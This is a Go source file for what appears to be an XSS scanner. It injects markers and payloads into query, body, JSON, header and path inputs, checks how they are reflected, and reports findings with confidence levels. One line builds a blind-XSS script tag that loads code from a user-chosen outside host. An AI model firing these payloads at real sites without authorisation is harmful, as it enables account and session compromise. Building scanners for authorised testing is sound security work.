package scan

import (
	"encoding/json"
	"errors"
	"net/url"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/fecailabs/spark/internal/detect"
	"github.com/fecailabs/spark/internal/httpx"
	"github.com/fecailabs/spark/internal/payload"
)

var errNoParam = errors.New("parameter not present")

var headerPoints = []string{"Referer", "User-Agent", "X-Forwarded-For", "X-Forwarded-Host", "X-Api-Version"}

type Finding struct {
	URL        string `json:"url"`
	Method     string `json:"method"`
	Param      string `json:"param"`
	Where      string `json:"where"`
	Context    string `json:"context"`
	Payload    string `json:"payload"`
	Survived   string `json:"survived,omitempty"`
	Confidence string `json:"confidence"`
}

type Options struct {
	Method      string
	Body        string
	Custom      []string
	Only        map[string]bool
	Blind       string
	Concurrency int
	Delay       time.Duration
}

type job struct {
	target string
	param  string
	where  string
}

func Run(client *httpx.Client, targets []string, options Options) []Finding {
	var jobs []job
	for _, target := range targets {
		for _, param := range queryParams(target) {
			if allowed(options.Only, param) {
				jobs = append(jobs, job{target, param, "query"})
			}
		}
		if options.Body != "" {
			trimmed := strings.TrimSpace(options.Body)
			if strings.HasPrefix(trimmed, "{") || strings.HasPrefix(trimmed, "[") {
				for _, pointer := range jsonLeaves(options.Body) {
					if allowed(options.Only, pointer) {
						jobs = append(jobs, job{target, pointer, "json"})
					}
				}
			} else {
				for _, param := range bodyParams(options.Body) {
					if allowed(options.Only, param) {
						jobs = append(jobs, job{target, param, "body"})
					}
				}
			}
		}
		for _, name := range headerPoints {
			if allowed(options.Only, name) {
				jobs = append(jobs, job{target, name, "reqheader"})
			}
		}
		for _, segment := range pathSegments(target) {
			if allowed(options.Only, segment) {
				jobs = append(jobs, job{target, segment, "path"})
			}
		}
	}

	concurrency := options.Concurrency
	if concurrency < 1 {
		concurrency = 1
	}
	semaphore := make(chan struct{}, concurrency)
	var mutex sync.Mutex
	var findings []Finding
	var waitGroup sync.WaitGroup

	for _, current := range jobs {
		waitGroup.Add(1)
		semaphore <- struct{}{}
		go func(item job) {
			defer waitGroup.Done()
			defer func() { <-semaphore }()
			if options.Delay > 0 {
				time.Sleep(options.Delay)
			}
			found := test(client, options, item)
			if len(found) > 0 {
				mutex.Lock()
				findings = append(findings, found...)
				mutex.Unlock()
			}
		}(current)
	}
	waitGroup.Wait()

	sort.Slice(findings, func(a, b int) bool {
		if findings[a].URL != findings[b].URL {
			return findings[a].URL < findings[b].URL
		}
		if findings[a].Param != findings[b].Param {
			return findings[a].Param < findings[b].Param
		}
		return findings[a].Context < findings[b].Context
	})
	return findings
}

func test(client *httpx.Client, options Options, item job) []Finding {
	marker := payload.Marker()
	response, err := send(client, options, item, marker)
	if err != nil {
		return nil
	}

	var results []Finding
	results = append(results, headerReflections(response.Header, marker, item, options.Method)...)

	if !detect.Reflected(response.Body, marker) {
		return results
	}

	contexts := gate(detect.Contexts(response.Body, marker), response.Header.Get("Content-Type"))
	if len(contexts) == 0 {
		return results
	}

	probeResponse, probeErr := send(client, options, item, payload.Probe(marker))
	survived := ""
	if probeErr == nil {
		survived = detect.Survivors(probeResponse.Body, marker)
	}

	for _, context := range contexts {
		if finding, ok := verify(client, options, item, context, survived); ok {
			results = append(results, finding)
		}
	}
	return results
}

func verify(client *httpx.Client, options Options, item job, context, survived string) (Finding, bool) {
	verifiers := payload.Verifiers(context, payload.Marker())
	verifiers = append(verifiers, options.Custom...)
	if options.Blind != "" {
		verifiers = append(verifiers, "\"><script src=//"+options.Blind+"></script>")
	}

	verifiers = append(verifiers, payload.Mutations(payload.Marker())...)

	for _, candidate := range verifiers {
		attempt, attemptErr := send(client, options, item, candidate)
		if attemptErr != nil {
			continue
		}
		if detect.RawReflectedUnescaped(attempt.Body, candidate) {
			confidence := "high"
			if detect.Inert(attempt.Body, candidate) {
				confidence = "medium"
			}
			return Finding{
				URL: item.target, Method: options.Method, Param: item.param, Where: item.where,
				Context: context, Payload: candidate, Survived: survived, Confidence: confidence,
			}, true
		}
	}

	if breaksOut(context, survived) {
		suggested := payload.Verifiers(context, "1")[0]
		return Finding{
			URL: item.target, Method: options.Method, Param: item.param, Where: item.where,
			Context: context, Payload: suggested, Survived: survived, Confidence: "medium",
		}, true
	}
	return Finding{}, false
}

func gate(contexts []string, contentType string) []string {
	lower := strings.ToLower(contentType)
	switch {
	case lower == "" || strings.Contains(lower, "html"):
		return contexts
	case strings.Contains(lower, "javascript"):
		return []string{"script"}
	case strings.Contains(lower, "json"):
		return []string{"json"}
	default:
		return nil
	}
}

func headerReflections(header map[string][]string, marker string, item job, method string) []Finding {
	var out []Finding
	for _, name := range []string{"Location", "Set-Cookie", "Refresh", "Link"} {
		for _, value := range header[name] {
			if strings.Contains(value, marker) {
				out = append(out, Finding{
					URL: item.target, Method: method, Param: item.param, Where: "header",
					Context: "header:" + name, Payload: marker, Confidence: "low",
				})
			}
		}
	}
	return out
}

func breaksOut(context, survived string) bool {
	switch context {
	case "html", "comment", "json":
		return containsRune(survived, '<') && containsRune(survived, '>')
	case "attr-double":
		return containsRune(survived, '"')
	case "attr-single":
		return containsRune(survived, '\'')
	case "attr-unquoted":
		return containsRune(survived, '=') || containsRune(survived, '>')
	case "script":
		return containsRune(survived, '<') || containsRune(survived, '\'') || containsRune(survived, '"')
	default:
		return false
	}
}

func containsRune(s string, r rune) bool {
	for _, c := range s {
		if c == r {
			return true
		}
	}
	return false
}

func send(client *httpx.Client, options Options, item job, value string) (*httpx.Response, error) {
	switch item.where {
	case "body":
		body, ok := injectBody(options.Body, item.param, value)
		if !ok {
			return nil, errNoParam
		}
		return client.Send("POST", item.target, body)
	case "json":
		body, ok := setJSON(options.Body, item.param, value)
		if !ok {
			return nil, errNoParam
		}
		return client.SendWith("POST", item.target, body, "application/json", nil)
	case "reqheader":
		return client.SendWith(options.Method, item.target, options.Body, "", map[string]string{item.param: value})
	case "path":
		target, ok := injectPath(item.target, item.param, value)
		if !ok {
			return nil, errNoParam
		}
		return client.Send(options.Method, target, options.Body)
	default:
		target, ok := injectQuery(item.target, item.param, value)
		if !ok {
			return nil, errNoParam
		}
		return client.Send(options.Method, target, options.Body)
	}
}

func pathSegments(raw string) []string {
	parsed, err := url.Parse(raw)
	if err != nil {
		return nil
	}
	var out []string
	for index, segment := range strings.Split(parsed.EscapedPath(), "/") {
		if segment != "" {
			out = append(out, strconv.Itoa(index))
		}
	}
	return out
}

func injectPath(raw, index, value string) (string, bool) {
	parsed, err := url.Parse(raw)
	if err != nil {
		return "", false
	}
	target, convErr := strconv.Atoi(index)
	if convErr != nil {
		return "", false
	}
	segments := strings.Split(parsed.EscapedPath(), "/")
	if target < 0 || target >= len(segments) {
		return "", false
	}
	segments[target] = url.PathEscape(value)
	parsed.RawPath = strings.Join(segments, "/")
	parsed.Path = decodePath(parsed.RawPath)
	return parsed.String(), true
}

func decodePath(escaped string) string {
	if decoded, err := url.PathUnescape(escaped); err == nil {
		return decoded
	}
	return escaped
}

func setJSON(body, pointer, value string) (string, bool) {
	var root interface{}
	if err := json.Unmarshal([]byte(body), &root); err != nil {
		return "", false
	}
	segments := strings.Split(strings.TrimPrefix(pointer, "/"), "/")
	if !assign(root, segments, value) {
		return "", false
	}
	encoded, err := json.Marshal(root)
	if err != nil {
		return "", false
	}
	return string(encoded), true
}

func assign(node interface{}, segments []string, value string) bool {
	if len(segments) == 0 {
		return false
	}
	key := pointerUnescape(segments[0])
	switch container := node.(type) {
	case map[string]interface{}:
		if len(segments) == 1 {
			container[key] = value
			return true
		}
		return assign(container[key], segments[1:], value)
	case []interface{}:
		position, err := strconv.Atoi(key)
		if err != nil || position < 0 || position >= len(container) {
			return false
		}
		if len(segments) == 1 {
			container[position] = value
			return true
		}
		return assign(container[position], segments[1:], value)
	default:
		return false
	}
}

func jsonLeaves(body string) []string {
	var root interface{}
	if err := json.Unmarshal([]byte(body), &root); err != nil {
		return nil
	}
	var out []string
	walkJSON(root, "", &out)
	return out
}

func walkJSON(node interface{}, path string, out *[]string) {
	switch value := node.(type) {
	case map[string]interface{}:
		keys := make([]string, 0, len(value))
		for key := range value {
			keys = append(keys, key)
		}
		sort.Strings(keys)
		for _, key := range keys {
			walkJSON(value[key], path+"/"+pointerEscape(key), out)
		}
	case []interface{}:
		for index := range value {
			walkJSON(value[index], path+"/"+strconv.Itoa(index), out)
		}
	case string:
		*out = append(*out, path)
	}
}

func pointerEscape(key string) string {
	key = strings.ReplaceAll(key, "~", "~0")
	return strings.ReplaceAll(key, "/", "~1")
}

func pointerUnescape(key string) string {
	key = strings.ReplaceAll(key, "~1", "/")
	return strings.ReplaceAll(key, "~0", "~")
}

func queryParams(target string) []string {
	parsed, err := url.Parse(target)
	if err != nil {
		return nil
	}
	var out []string
	for key := range parsed.Query() {
		out = append(out, key)
	}
	sort.Strings(out)
	return out
}

func bodyParams(body string) []string {
	values, err := url.ParseQuery(body)
	if err != nil {
		return nil
	}
	var out []string
	for key := range values {
		out = append(out, key)
	}
	sort.Strings(out)
	return out
}

func injectQuery(raw, param, value string) (string, bool) {
	parsed, err := url.Parse(raw)
	if err != nil {
		return "", false
	}
	query := parsed.Query()
	if _, ok := query[param]; !ok {
		return "", false
	}
	query.Set(param, value)
	parsed.RawQuery = query.Encode()
	return parsed.String(), true
}

func injectBody(body, param, value string) (string, bool) {
	values, err := url.ParseQuery(body)
	if err != nil {
		return "", false
	}
	if _, ok := values[param]; !ok {
		return "", false
	}
	values.Set(param, value)
	return values.Encode(), true
}

func allowed(only map[string]bool, param string) bool {
	if len(only) == 0 {
		return true
	}
	return only[param]
}
